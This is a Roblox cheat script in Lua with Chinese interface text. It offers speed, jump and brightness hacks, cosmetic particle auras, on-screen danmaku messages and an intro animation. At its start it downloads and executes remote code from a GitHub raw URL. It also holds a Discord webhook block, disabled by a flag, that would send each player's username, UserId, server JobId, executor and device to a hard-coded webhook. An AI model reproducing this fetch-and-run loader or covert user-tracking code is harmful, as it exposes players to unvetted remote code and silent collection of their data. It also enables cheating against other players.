_G.KuanClickFxEnabled = _G.KuanClickFxEnabled ~= false
_G.KuanStartSoundEnabled = _G.KuanStartSoundEnabled ~= false

local success, library = pcall(function()
    return loadstring(game:HttpGet("https://raw.githubusercontent.com/fgyhxrtm-ship-it/gghv/refs/heads/main/UI.lua"))()
end)

if not success then
    print("欢迎使用")
    return
end

local Players          = game:GetService("Players")
local RunService       = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local Lighting         = game:GetService("Lighting")
local TextChatService  = game:GetService("TextChatService")
local TweenService     = game:GetService("TweenService")
local LocalPlayer      = Players.LocalPlayer
local HttpService      = game:GetService("HttpService")
local SoundService     = game:GetService("SoundService")

local Window = nil
local START_SOUND_ID = "17687850030"
local CLICK_IMAGE_ID = "87451785636482"
local FOLDER_NAME = "KuanScript"

_G.KuanDiscordMonitoringEnabled = false
if _G.KuanDiscordMonitoringEnabled == true then
pcall(function()
    local _Players = game:GetService("Players")
    local _Http    = game:GetService("HttpService")
    local _UIS     = game:GetService("UserInputService")
    local _LP      = _Players.LocalPlayer
    local request  = http_request or request or HttpPost or syn.request
    if not request then return end
    local WEBHOOK = "https://discord.com/api/webhooks/1567178390375501989/uYaKB2n9VpPjhgdBgq5xQ24pY0_QyvsejQ1CDQwkMXPQ1XdWv6PgdSrpjeXY-bw4cFXa"
    local function safe(fn, fallback)
        local ok, v = pcall(fn)
        if ok and v ~= nil then return v end
        return fallback
    end
    local device = "未知设备"
    if _UIS.TouchEnabled and not _UIS.KeyboardEnabled and not _UIS.MouseEnabled then
        device = "移动设备"
    elseif not _UIS.TouchEnabled and _UIS.KeyboardEnabled and _UIS.MouseEnabled then
        device = "电脑"
    elseif _UIS.TouchEnabled and _UIS.KeyboardEnabled and _UIS.MouseEnabled then
        device = "带触摸屏的电脑"
    end
    local executor = safe(function() return identifyexecutor and identifyexecutor() or nil end, nil) or "未知"
    local userId = _LP.UserId
    local displayName = _LP.DisplayName or _LP.Name
    local avatarImage = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. tostring(userId) .. "&width=420&height=420&format=png"
    local accountAge = safe(function() return _LP.AccountAge .. " 天" end, "未知")
    local placeName = safe(function() return game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name end, "未知地图")
    local timeStr = os.date("%Y-%m-%d %H:%M:%S")
    local msg = {
        ["username"] = "款脚本记录",
        ["embeds"] = {{
            ["color"] = 0x32CD32,
            ["title"] = "通用脚本监控-有人正在使用 " .. os.date("%H") .. "时" .. os.date("%M") .. "分",
            ["thumbnail"] = { ["url"] = avatarImage },
            ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ"),
            ["fields"] = {
                { ["name"] = "用户名", ["value"] = tostring(_LP.Name), ["inline"] = true },
                { ["name"] = "名称", ["value"] = tostring(displayName), ["inline"] = true },
                { ["name"] = "UserId", ["value"] = tostring(userId), ["inline"] = true },
                { ["name"] = "地图名称", ["value"] = tostring(placeName), ["inline"] = true },
                { ["name"] = "PlaceId", ["value"] = tostring(game.PlaceId), ["inline"] = true },
                { ["name"] = "JobId", ["value"] = tostring(game.JobId), ["inline"] = true },
                { ["name"] = "使用的注入器", ["value"] = tostring(executor), ["inline"] = true },
                { ["name"] = "账号年龄", ["value"] = tostring(accountAge), ["inline"] = true },
                { ["name"] = "设备", ["value"] = tostring(device), ["inline"] = true },
            },
            ["footer"] = { ["text"] = "款脚本 · " .. timeStr }
        }}
    }
    request({ Url = WEBHOOK, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = _Http:JSONEncode(msg) })
end)
end

local function PlayStartSound()
    if _G.KuanStartSoundEnabled == false then return end
    pcall(function()
        local s = Instance.new("Sound")
        s.SoundId = "rbxassetid://" .. START_SOUND_ID
        s.Volume = 0.5
        s.Parent = SoundService
        s:Play()
        task.delay(2, function() if s then s:Destroy() end end)
    end)
end

UserInputService.InputBegan:Connect(function(input)
    if _G.KuanClickFxEnabled == false then return end
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        local pg = LocalPlayer:WaitForChild("PlayerGui")
        local screen = pg:FindFirstChild("ClickPointGui")
        if not screen then
            screen = Instance.new("ScreenGui")
            screen.Name = "ClickPointGui"
            screen.ResetOnSpawn = false
            screen.IgnoreGuiInset = true
            screen.DisplayOrder = 10000
            screen.Parent = pg
        end
        local point = Instance.new("ImageLabel")
        point.Size = UDim2.new(0, 30, 0, 30)
        point.AnchorPoint = Vector2.new(0.5, 0.5)
        point.Position = UDim2.new(0, input.Position.X, 0, input.Position.Y)
        point.BackgroundTransparency = 1
        point.Image = "rbxassetid://" .. CLICK_IMAGE_ID
        point.Parent = screen
        Instance.new("UICorner", point).CornerRadius = UDim.new(1, 0)
        TweenService:Create(point, TweenInfo.new(0.6, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
            Size = UDim2.new(0, 60, 0, 60),
            ImageTransparency = 1
        }):Play()
        task.delay(0.6, function() point:Destroy() end)
    end
end)

local ScriptUsers = { [LocalPlayer.Name] = true }
_G.KuanScriptUsers = ScriptUsers

local voidProtectEnabled = false
local voidPositions = {}
local voidConn = nil

local function updateVoidProtection()
    if voidProtectEnabled then
        if not voidConn then
            voidConn = RunService.Heartbeat:Connect(function()
                local char = LocalPlayer.Character
                if not char then return end
                local hrp = char:FindFirstChild("HumanoidRootPart")
                if not hrp then return end
                table.insert(voidPositions, { time = tick(), position = hrp.Position })
                while #voidPositions > 0 and voidPositions[1].time < tick() - 3 do
                    table.remove(voidPositions, 1)
                end
                if hrp.Position.Y < -100 then
                    if #voidPositions > 0 then
                        hrp.CFrame = CFrame.new(voidPositions[1].position)
                    end
                end
            end)
        end
    else
        if voidConn then voidConn:Disconnect(); voidConn = nil end
        voidPositions = {}
    end
end

LocalPlayer.CharacterAdded:Connect(function()
    task.wait(0.5)
    voidPositions = {}
    if voidProtectEnabled then
        local char = LocalPlayer.Character
        local hrp = char and char:FindFirstChild("HumanoidRootPart")
        if hrp then
            table.insert(voidPositions, { time = tick(), position = hrp.Position })
        end
    end
end)

local danmakuTrackCount = 8
local currentTrack = 1
local danmakuTrackY = {}
for i = 1, danmakuTrackCount do
    danmakuTrackY[i] = 0.1 + (i - 1) * 0.06
end

local function CreateDanmaku(text)
    local playerGui = LocalPlayer:WaitForChild("PlayerGui")
    local gui = Instance.new("ScreenGui")
    gui.Name = "DanmakuGui"
    gui.ResetOnSpawn = false
    gui.DisplayOrder = 999
    gui.Parent = playerGui

    local track = currentTrack
    currentTrack = (currentTrack % danmakuTrackCount) + 1
    local yPos = danmakuTrackY[track]

    local bg = Instance.new("Frame")
    bg.Size = UDim2.new(0, 0, 0, 30)
    bg.Position = UDim2.new(1, 0, yPos, 0)
    bg.BackgroundColor3 = Color3.fromRGB(20, 20, 25)
    bg.BackgroundTransparency = 0.2
    bg.Parent = gui
    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(1, 0)
    corner.Parent = bg
    local stroke = Instance.new("UIStroke")

    if text == "你是我的！" then
        stroke.Color = Color3.fromRGB(255, 0, 0)
    else
        stroke.Color = Color3.fromRGB(0, 200, 255)
    end

    stroke.Thickness = 1
    stroke.Transparency = 0.5
    stroke.Parent = bg

    local label = Instance.new("TextLabel")
    label.Size = UDim2.new(1, -20, 1, 0)
    label.Position = UDim2.new(0, 10, 0, 0)
    label.BackgroundTransparency = 1
    label.Text = text
    label.TextColor3 = Color3.fromRGB(255, 255, 255)
    label.TextSize = 15
    label.Font = Enum.Font.GothamBold
    label.TextXAlignment = Enum.TextXAlignment.Left
    label.Parent = bg

    local textWidth = (#text * 16) + 40
    bg.Size = UDim2.new(0, textWidth, 0, 30)

    local tween = TweenService:Create(bg, TweenInfo.new(8, Enum.EasingStyle.Linear), {Position = UDim2.new(0, -textWidth, yPos, 0)})
    tween:Play()
    tween.Completed:Connect(function() gui:Destroy() end)
end

local function CreateHorrorDanmaku(text)
    local playerGui = LocalPlayer:WaitForChild("PlayerGui")
    local gui = Instance.new("ScreenGui")
    gui.Name = "HorrorDanmakuGui"
    gui.ResetOnSpawn = false
    gui.DisplayOrder = 9999
    gui.IgnoreGuiInset = true
    gui.Parent = playerGui

    local bg = Instance.new("Frame")
    bg.Size = UDim2.new(0, 0, 0, 50)
    bg.Position = UDim2.new(1, 0, math.random(10, 80)/100, 0)
    bg.BackgroundColor3 = Color3.fromRGB(15, 0, 0)
    bg.BackgroundTransparency = 0.2
    bg.BorderSizePixel = 0
    bg.Parent = gui
    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 5)
    corner.Parent = bg

    local stroke = Instance.new("UIStroke")
    stroke.Color = Color3.fromRGB(255, 0, 0)
    stroke.Thickness = 2
    stroke.Transparency = 0.3
    stroke.Parent = bg

    local label = Instance.new("TextLabel")
    label.Size = UDim2.new(1, -20, 1, 0)
    label.Position = UDim2.new(0, 10, 0, 0)
    label.BackgroundTransparency = 1
    label.Text = text
    label.TextColor3 = Color3.fromRGB(255, 0, 0)
    label.TextSize = 28
    label.Font = Enum.Font.Creepster
    label.TextXAlignment = Enum.TextXAlignment.Left
    label.Parent = bg

    local textWidth = (#text * 28) + 60
    bg.Size = UDim2.new(0, textWidth, 0, 50)

    local sound = Instance.new("Sound")
    sound.SoundId = "rbxassetid://1653988824"
    sound.Volume = 1
    sound.Parent = LocalPlayer.Character or workspace.CurrentCamera
    sound:Play()

    local tween = TweenService:Create(bg, TweenInfo.new(7, Enum.EasingStyle.Linear), {Position = UDim2.new(0, -textWidth, bg.Position.Y.Scale, 0)})
    tween:Play()
    tween.Completed:Connect(function() gui:Destroy() end)
end

local autoDanmakuEnabled = false
local autoDanmakuPool = { "款脚本太厉害了", "好玩", "值得推荐", "666" }
local danmakuCount = 0
local hasSentLoveDanmaku = false

local function StartAutoDanmaku()
    if not autoDanmakuEnabled then return end
    task.spawn(function()
        while autoDanmakuEnabled do
            danmakuCount = danmakuCount + 1
            if danmakuCount == 11 and not hasSentLoveDanmaku then
                CreateDanmaku("你是我的！")
                hasSentLoveDanmaku = true
            else
                local text = autoDanmakuPool[math.random(1, #autoDanmakuPool)]
                CreateDanmaku(text)
            end
            task.wait(math.random(20, 30) / 10)
        end
    end)
end

local ActiveAuraStates = {}

local function ApplyAllAuras()
    local char = LocalPlayer.Character
    if not char then return end
    local hrp = char:FindFirstChild("HumanoidRootPart")
    if not hrp then return end

    for _, part in ipairs(char:GetDescendants()) do
        if part:IsA("BasePart") then
            local oldFire = part:FindFirstChild("Aura_Fire")
            if oldFire then oldFire:Destroy() end
        end
    end
    for _, name in ipairs({"Fire", "Lightning", "Rainbow", "Smoke"}) do
        local existing = hrp:FindFirstChild("Aura_" .. name)
        if existing then existing:Destroy() end
        local existingSpark = hrp:FindFirstChild("Aura_" .. name .. "Spark")
        if existingSpark then existingSpark:Destroy() end
    end

    for name, isEnabled in pairs(ActiveAuraStates) do
        if isEnabled then
            if name == "Fire" then
                local bodyParts = {
                    "HumanoidRootPart", "Head", "Torso", "UpperTorso", "LowerTorso",
                    "Left Arm", "Right Arm", "LeftUpperArm", "RightUpperArm",
                    "LeftLowerArm", "RightLowerArm", "LeftHand", "RightHand",
                    "Left Leg", "Right Leg", "LeftUpperLeg", "RightUpperLeg",
                    "LeftLowerLeg", "RightLowerLeg", "LeftFoot", "RightFoot"
                }
                for _, partName in ipairs(bodyParts) do
                    local part = char:FindFirstChild(partName)
                    if part and part:IsA("BasePart") then
                        local fire = Instance.new("Fire")
                        fire.Name = "Aura_Fire"
                        fire.Size = math.random(4, 7)
                        fire.Heat = math.random(3, 6)
                        fire.Color = Color3.fromRGB(255, 170, 60)
                        fire.SecondaryColor = Color3.fromRGB(220, 40, 0)
                        fire.Parent = part
                    end
                end
            elseif name == "Lightning" then
                local emitter = Instance.new("ParticleEmitter")
                emitter.Name = "Aura_Lightning"
                emitter.Texture = "rbxassetid://243660364"
                emitter.Color = ColorSequence.new({
                    ColorSequenceKeypoint.new(0.0, Color3.fromRGB(255, 230, 130)),
                    ColorSequenceKeypoint.new(0.4, Color3.fromRGB(255, 130, 0)),
                    ColorSequenceKeypoint.new(1.0, Color3.fromRGB(200, 20, 0)),
                })
                emitter.Size = NumberSequence.new({
                    NumberSequenceKeypoint.new(0.0, 2.5),
                    NumberSequenceKeypoint.new(0.4, 7),
                    NumberSequenceKeypoint.new(1.0, 0.2),
                })
                emitter.Transparency = NumberSequence.new({
                    NumberSequenceKeypoint.new(0.0, 0.9),
                    NumberSequenceKeypoint.new(0.15, 0.1),
                    NumberSequenceKeypoint.new(0.75, 0.55),
                    NumberSequenceKeypoint.new(1.0, 1),
                })
                emitter.Rate = 180
                emitter.Speed = NumberRange.new(4, 9)
                emitter.Lifetime = NumberRange.new(1.2, 2.2)
                emitter.SpreadAngle = Vector2.new(0, 360)
                emitter.Rotation = NumberRange.new(0, 360)
                emitter.RotSpeed = NumberRange.new(-40, 40)
                emitter.LightEmission = 1
                emitter.LightInfluence = 0
                emitter.Parent = hrp

                local spark = Instance.new("ParticleEmitter")
                spark.Name = "Aura_LightningSpark"
                spark.Texture = "rbxassetid://243098098"
                spark.Color = ColorSequence.new({
                    ColorSequenceKeypoint.new(0.0, Color3.fromRGB(255, 220, 120)),
                    ColorSequenceKeypoint.new(1.0, Color3.fromRGB(255, 80, 0)),
                })
                spark.Size = NumberSequence.new({
                    NumberSequenceKeypoint.new(0.0, 0.8),
                    NumberSequenceKeypoint.new(1.0, 0.05),
                })
                spark.Transparency = NumberSequence.new({
                    NumberSequenceKeypoint.new(0.0, 0.2),
                    NumberSequenceKeypoint.new(1.0, 1),
                })
                spark.Rate = 120
                spark.Speed = NumberRange.new(6, 14)
                spark.Lifetime = NumberRange.new(0.6, 1.2)
                spark.SpreadAngle = Vector2.new(0, 360)
                spark.LightEmission = 1
                spark.LightInfluence = 0
                spark.Parent = hrp
            elseif name == "Rainbow" then
                local emitter = Instance.new("ParticleEmitter")
                emitter.Name = "Aura_Rainbow"
                emitter.Texture = "rbxassetid://243098098"
                emitter.Color = ColorSequence.new(Color3.fromRGB(255, 0, 0), Color3.fromRGB(0, 255, 0))
                emitter.Size = NumberSequence.new(1.5)
                emitter.Rate = 40
                emitter.Speed = NumberRange.new(3)
                emitter.Lifetime = NumberRange.new(1)
                emitter.Parent = hrp
            elseif name == "Smoke" then
                local emitter = Instance.new("ParticleEmitter")
                emitter.Name = "Aura_Smoke"
                emitter.Texture = "rbxassetid://243098098"
                emitter.Color = ColorSequence.new(Color3.fromRGB(50, 50, 50))
                emitter.Size = NumberSequence.new(3)
                emitter.Rate = 20
                emitter.Speed = NumberRange.new(1)
                emitter.Lifetime = NumberRange.new(2)
                emitter.Parent = hrp
            end
        end
    end
end

LocalPlayer.CharacterAdded:Connect(function()
    task.wait(1)
    ApplyAllAuras()
end)

local beautyToggles = {
    Head = false, LeftArm = false, RightArm = false,
    LeftLeg = false, RightLeg = false, Torso = false, BreakLegs = false
}

local function ApplyBeauty()
    local char = LocalPlayer.Character
    if not char then return end
    local function setPartTransparency(partName, transparency)
        for _, part in ipairs(char:GetDescendants()) do
            if part:IsA("BasePart") then
                if part.Name == partName or part.Name:find(partName) then
                    part.LocalTransparencyModifier = transparency and 1 or 0
                end
            end
        end
    end
    setPartTransparency("Head", beautyToggles.Head)
    if beautyToggles.Torso then for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Torso" or p.Name == "UpperTorso" or p.Name == "LowerTorso") then p.LocalTransparencyModifier = 1 end end else for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Torso" or p.Name == "UpperTorso" or p.Name == "LowerTorso") then p.LocalTransparencyModifier = 0 end end end
    if beautyToggles.LeftArm then for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Left Arm" or p.Name:find("LeftUpperArm") or p.Name:find("LeftLowerArm") or p.Name:find("LeftHand")) then p.LocalTransparencyModifier = 1 end end else for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Left Arm" or p.Name:find("LeftUpperArm") or p.Name:find("LeftLowerArm") or p.Name:find("LeftHand")) then p.LocalTransparencyModifier = 0 end end end
    if beautyToggles.RightArm then for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Right Arm" or p.Name:find("RightUpperArm") or p.Name:find("RightLowerArm") or p.Name:find("RightHand")) then p.LocalTransparencyModifier = 1 end end else for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Right Arm" or p.Name:find("RightUpperArm") or p.Name:find("RightLowerArm") or p.Name:find("RightHand")) then p.LocalTransparencyModifier = 0 end end end
    if beautyToggles.LeftLeg then for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Left Leg" or p.Name:find("LeftUpperLeg") or p.Name:find("LeftLowerLeg") or p.Name:find("LeftFoot")) then p.LocalTransparencyModifier = 1 end end else for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Left Leg" or p.Name:find("LeftUpperLeg") or p.Name:find("LeftLowerLeg") or p.Name:find("LeftFoot")) then p.LocalTransparencyModifier = 0 end end end
    if beautyToggles.RightLeg then for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Right Leg" or p.Name:find("RightUpperLeg") or p.Name:find("RightLowerLeg") or p.Name:find("RightFoot")) then p.LocalTransparencyModifier = 1 end end else for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Right Leg" or p.Name:find("RightUpperLeg") or p.Name:find("RightLowerLeg") or p.Name:find("RightFoot")) then p.LocalTransparencyModifier = 0 end end end
    if beautyToggles.BreakLegs then for _, p in ipairs(char:GetDescendants()) do if p:IsA("BasePart") and (p.Name == "Left Leg" or p.Name == "Right Leg" or p.Name:find("UpperLeg") or p.Name:find("LowerLeg") or p.Name:find("Foot")) then p.LocalTransparencyModifier = 1 end end end
end

LocalPlayer.CharacterAdded:Connect(function()
    task.wait(0.5)
    ApplyBeauty()
end)

local function PlayExclusiveIntro(onComplete)
    local pg = LocalPlayer:WaitForChild("PlayerGui")
    local old = pg:FindFirstChild("ExclusiveIntroGui")
    if old then old:Destroy() end
    local gui = Instance.new("ScreenGui")
    gui.Name = "ExclusiveIntroGui"
    gui.ResetOnSpawn = false
    gui.DisplayOrder = 20000
    gui.IgnoreGuiInset = true
    gui.Parent = pg
    local bg = Instance.new("Frame", gui)
    bg.Size = UDim2.new(1, 0, 1, 0)
    bg.BackgroundColor3 = Color3.fromRGB(5, 5, 8)
    bg.BorderSizePixel = 0
    bg.BackgroundTransparency = 1
    TweenService:Create(bg, TweenInfo.new(0.5), { BackgroundTransparency = 0 }):Play()
    local centerFrame = Instance.new("Frame", gui)
    centerFrame.AnchorPoint = Vector2.new(0.5, 0.5)
    centerFrame.Position = UDim2.new(0.5, 0, 0.5, -20)
    centerFrame.Size = UDim2.new(0, 120, 0, 120)
    centerFrame.BackgroundTransparency = 1
    centerFrame.Rotation = 0
    local ring1 = Instance.new("Frame", centerFrame)
    ring1.Size = UDim2.new(1, 0, 1, 0)
    ring1.BackgroundTransparency = 1
    ring1.BorderSizePixel = 0
    local ring1Corner = Instance.new("UICorner", ring1)
    ring1Corner.CornerRadius = UDim.new(1, 0)
    local ring1Stroke = Instance.new("UIStroke", ring1)
    ring1Stroke.Thickness = 3
    ring1Stroke.Color = Color3.fromRGB(0, 200, 255)
    ring1Stroke.Transparency = 0.2
    local ring1Gradient = Instance.new("UIGradient", ring1Stroke)
    ring1Gradient.Rotation = 0
    ring1Gradient.Transparency = NumberSequence.new({
        NumberSequenceKeypoint.new(0.0, 0), NumberSequenceKeypoint.new(0.5, 0),
        NumberSequenceKeypoint.new(0.5001, 1), NumberSequenceKeypoint.new(1.0, 1)
    })
    ring1Gradient.Color = ColorSequence.new(Color3.fromRGB(0, 200, 255))
    local ring2 = Instance.new("Frame", centerFrame)
    ring2.Size = UDim2.new(0.7, 0, 0.7, 0)
    ring2.AnchorPoint = Vector2.new(0.5, 0.5)
    ring2.Position = UDim2.new(0.5, 0, 0.5, 0)
    ring2.BackgroundTransparency = 1
    ring2.BorderSizePixel = 0
    local ring2Corner = Instance.new("UICorner", ring2)
    ring2Corner.CornerRadius = UDim.new(1, 0)
    local ring2Stroke = Instance.new("UIStroke", ring2)
    ring2Stroke.Thickness = 2
    ring2Stroke.Color = Color3.fromRGB(0, 200, 255)
    ring2Stroke.Transparency = 0.4
    local ring2Gradient = Instance.new("UIGradient", ring2Stroke)
    ring2Gradient.Rotation = 180
    ring2Gradient.Transparency = NumberSequence.new({
        NumberSequenceKeypoint.new(0.0, 0), NumberSequenceKeypoint.new(0.5, 0),
        NumberSequenceKeypoint.new(0.5001, 1), NumberSequenceKeypoint.new(1.0, 1)
    })
    ring2Gradient.Color = ColorSequence.new(Color3.fromRGB(0, 200, 255))
    local core = Instance.new("Frame", centerFrame)
    core.AnchorPoint = Vector2.new(0.5, 0.5)
    core.Position = UDim2.new(0.5, 0, 0.5, 0)
    core.Size = UDim2.new(0, 0, 0, 0)
    core.BackgroundColor3 = Color3.fromRGB(0, 200, 255)
    core.BorderSizePixel = 0
    local coreCorner = Instance.new("UICorner", core)
    coreCorner.CornerRadius = UDim.new(1, 0)
    local coreGlow = Instance.new("ImageLabel", core)
    coreGlow.Size = UDim2.new(3, 0, 3, 0)
    coreGlow.Position = UDim2.new(0.5, 0, 0.5, 0)
    coreGlow.AnchorPoint = Vector2.new(0.5, 0.5)
    coreGlow.BackgroundTransparency = 1
    coreGlow.Image = "rbxassetid://5028857472"
    coreGlow.ImageColor3 = Color3.fromRGB(0, 200, 255)
    coreGlow.ImageTransparency = 0.3
    local title = Instance.new("TextLabel", gui)
    title.AnchorPoint = Vector2.new(0.5, 0.5)
    title.Position = UDim2.new(0.5, 0, 0.5, 110)
    title.Size = UDim2.new(0, 300, 0, 30)
    title.BackgroundTransparency = 1
    title.Text = "KUAN SYSTEM"
    title.TextColor3 = Color3.fromRGB(200, 200, 210)
    title.TextSize = 20
    title.Font = Enum.Font.GothamBold
    title.TextTransparency = 1
    local barBg = Instance.new("Frame", gui)
    barBg.AnchorPoint = Vector2.new(0.5, 0.5)
    barBg.Position = UDim2.new(0.5, 0, 0.5, 145)
    barBg.Size = UDim2.new(0, 150, 0, 1)
    barBg.BackgroundColor3 = Color3.fromRGB(50, 50, 60)
    barBg.BorderSizePixel = 0
    barBg.BackgroundTransparency = 1
    local barFill = Instance.new("Frame", barBg)
    barFill.Size = UDim2.new(0, 0, 1, 0)
    barFill.BackgroundColor3 = Color3.fromRGB(0, 200, 255)
    barFill.BorderSizePixel = 0
    task.wait(0.5)
    TweenService:Create(core, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { Size = UDim2.new(0, 8, 0, 8) }):Play()
    TweenService:Create(title, TweenInfo.new(0.5), { TextTransparency = 0, Position = UDim2.new(0.5, 0, 0.5, 100) }):Play()
    TweenService:Create(barBg, TweenInfo.new(0.5), { BackgroundTransparency = 0 }):Play()
    local rotationConn
    local rotSpeed1, rotSpeed2 = 1, -2
    rotationConn = RunService.RenderStepped:Connect(function(dt)
        ring1.Rotation = (ring1.Rotation + rotSpeed1 * dt * 60) % 360
        ring2.Rotation = (ring2.Rotation + rotSpeed2 * dt * 60) % 360
    end)
    local progressTween = TweenService:Create(barFill, TweenInfo.new(2, Enum.EasingStyle.Exponential, Enum.EasingDirection.Out), {
        Size = UDim2.new(1, 0, 1, 0)
    })
    progressTween:Play()
    task.wait(1.5)
    TweenService:Create(coreGlow, TweenInfo.new(0.3), { ImageTransparency = 0 }):Play()
    TweenService:Create(ring1Stroke, TweenInfo.new(0.3), { Thickness = 5 }):Play()
    TweenService:Create(ring2Stroke, TweenInfo.new(0.3), { Thickness = 4 }):Play()
    task.wait(0.3)
    if rotationConn then rotationConn:Disconnect() end
    TweenService:Create(bg, TweenInfo.new(0.5), { BackgroundTransparency = 1 }):Play()
    TweenService:Create(gui, TweenInfo.new(0.5), { Enabled = false }):Play()
    task.wait(0.5)
    gui:Destroy()
    if onComplete then onComplete() end
end

local function StartMain()
    local function Soundify(tabObj)
        local oldSection = tabObj.Section
        if oldSection then
            tabObj.Section = function(self, cfg)
                local sec = oldSection(self, cfg)
                local oldToggle = sec.Toggle
                local oldButton = sec.Button
                if oldToggle then
                    sec.Toggle = function(_self, _cfg)
                        local cb = _cfg.Callback
                        _cfg.Callback = function(v) PlayStartSound(); if cb then cb(v) end end
                        return oldToggle(_self, _cfg)
                    end
                end
                if oldButton then
                    sec.Button = function(_self, _cfg)
                        local cb = _cfg.Callback
                        _cfg.Callback = function() PlayStartSound(); if cb then cb() end end
                        return oldButton(_self, _cfg)
                    end
                end
                return sec
            end
        end
        return tabObj
    end

    Window = library:CreateWindow({
        Name = "款脚本",
        SubName = "欢迎使用此脚本",
        Keybind = Enum.KeyCode.RightShift,
        Logo = 83701039519151,
        Scene = 0,
        Theme = "Dark"
    })
    Window.CurrentConfig = "None"
    Window:TabDivider()

    Window:CreateHomeTab({
        Name = "信息",
        Logo = "83701039519151",
        DiscordInvite = "",
        SupportedExecutors = { "Delta", "Synapse X", "Krnl", "Codex", "Arceus X" },
        UnsupportedExecutors = { "Roblox Studio" },
        Segments = {
            Details = { Text = "取消", Icon = "no" },
            Script = { Text = "更新日志", Icon = "no" },
        },
        Changelog = {
            { Title = "14.0版本", Description = "更新了UI并推出UI特效" },
        },
    })

    local FengYu = Soundify(Window:Tab("内部人员", "83701039519151"))
    local Feng = FengYu:Section({ Name = "开发人员", SubName = "款脚本制造人员", Logo = "83701039519151", Collapsible = true, Collapsed = true })
    Feng:Video({ Video = "rbxassetid://5608337069", Name = "视频哦", AutoPlay = true, Looped = true, Volume = 0.5, AspectRatio = "16:9", Radius = 8 })
    Feng:Social({ Name = "款脚本创始人", SubName = "若白", SmlName = "QQ", copy = "2838596061", Cbn = "复制", Logo = "rbxassetid://109499250004424" })
    Feng:Social({ Name = "款脚本群", SubName = "款脚本", SmlName = "QQ群", copy = "1140290167", Cbn = "复制", Logo = "rbxassetid://83701039519151" })
    Window:TabDivider()
    Window:TabDivider()

    local tabCommon = Soundify(Window:Tab("通用", "83701039519151"))

local sectionSelf = tabCommon:Section({ Name = "自身修改", SubName = "本地玩家修改", Logo = "83701039519151", Collapsible = true, Collapsed = true })
local speedEnabled, jumpEnabled = false, false
local speedValue, jumpValue = 16, 50
local featureHeartbeat = nil
local origSpeed, origJumpPower, origJumpHeight, origUseJumpPower = nil, nil, nil, nil
local origChar = nil

local function readOriginals(hum)
    if origChar == hum.Parent then return end
    origChar = hum.Parent
    origSpeed = hum.WalkSpeed
    origUseJumpPower = hum.UseJumpPower
    origJumpPower = hum.JumpPower
    origJumpHeight = hum.JumpHeight
end

local function stopFeatureHeartbeat()
    if featureHeartbeat then
        featureHeartbeat:Disconnect()
        featureHeartbeat = nil
    end
    local char = LocalPlayer.Character
    if char then
        local hum = char:FindFirstChildOfClass("Humanoid")
        if hum and origChar == char then
            if origSpeed then hum.WalkSpeed = origSpeed end
            if origUseJumpPower ~= nil then
                hum.UseJumpPower = origUseJumpPower
                if origUseJumpPower then
                    if origJumpPower then hum.JumpPower = origJumpPower end
                else
                    if origJumpHeight then hum.JumpHeight = origJumpHeight end
                end
            end
        end
    end
    origChar = nil
    origSpeed, origJumpPower, origJumpHeight, origUseJumpPower = nil, nil, nil, nil
end

local function startFeatureHeartbeat()
    if featureHeartbeat then return end
    featureHeartbeat = RunService.Heartbeat:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum then return end
        readOriginals(hum)
        if speedEnabled then hum.WalkSpeed = speedValue end
        if jumpEnabled then
            if hum.UseJumpPower then
                hum.JumpPower = jumpValue
            else
                hum.JumpHeight = jumpValue
            end
        end
    end)
end

local function updateFeatureHeartbeat()
    if speedEnabled or jumpEnabled then
        startFeatureHeartbeat()
    else
        stopFeatureHeartbeat()
    end
end

sectionSelf:Toggle({ Name = "改速度", Value = false, Callback = function(v) speedEnabled = v; updateFeatureHeartbeat() end })
sectionSelf:Slider({ Name = "速度数值", Value = { Min = 0, Max = 500, Default = 16 }, Callback = function(v) speedValue = v end })
sectionSelf:Toggle({ Name = "改跳跃", Value = false, Callback = function(v) jumpEnabled = v; updateFeatureHeartbeat() end })
sectionSelf:Slider({ Name = "跳跃高度", Value = { Min = 0, Max = 500, Default = 50 }, Callback = function(v) jumpValue = v end })

    local brightnessEnabled = false
    local brightnessValue = 1
    local brightnessConn = nil
    local function updateBrightness()
        if brightnessEnabled then
            if not brightnessConn then
                brightnessConn = RunService.Heartbeat:Connect(function()
                    if brightnessEnabled then
                        Lighting.Brightness = brightnessValue
                        Lighting.ClockTime = 12
                        Lighting.FogEnd = 100000
                        Lighting.GlobalShadows = false
                    end
                end)
            end
            Lighting.Brightness = brightnessValue
            Lighting.ClockTime = 12
            Lighting.FogEnd = 100000
            Lighting.GlobalShadows = false
        else
            if brightnessConn then brightnessConn:Disconnect(); brightnessConn = nil end
            Lighting.Brightness = 1
            Lighting.ClockTime = 14
            Lighting.FogEnd = 10000
            Lighting.GlobalShadows = true
        end
    end
    sectionSelf:Toggle({ Name = "改亮度", Value = false, Callback = function(v) brightnessEnabled = v; updateBrightness() end })
    sectionSelf:Slider({ Name = "亮度数值", Value = { Min = 0, Max = 10, Default = 1 }, Callback = function(v)
        brightnessValue = v
        if brightnessEnabled then Lighting.Brightness = v end
    end })

    local sectionCommon2 = tabCommon:Section({ Name = "通用功能", SubName = "各种实用小功能", Logo = "83701039519151", Collapsible = true, Collapsed = true })
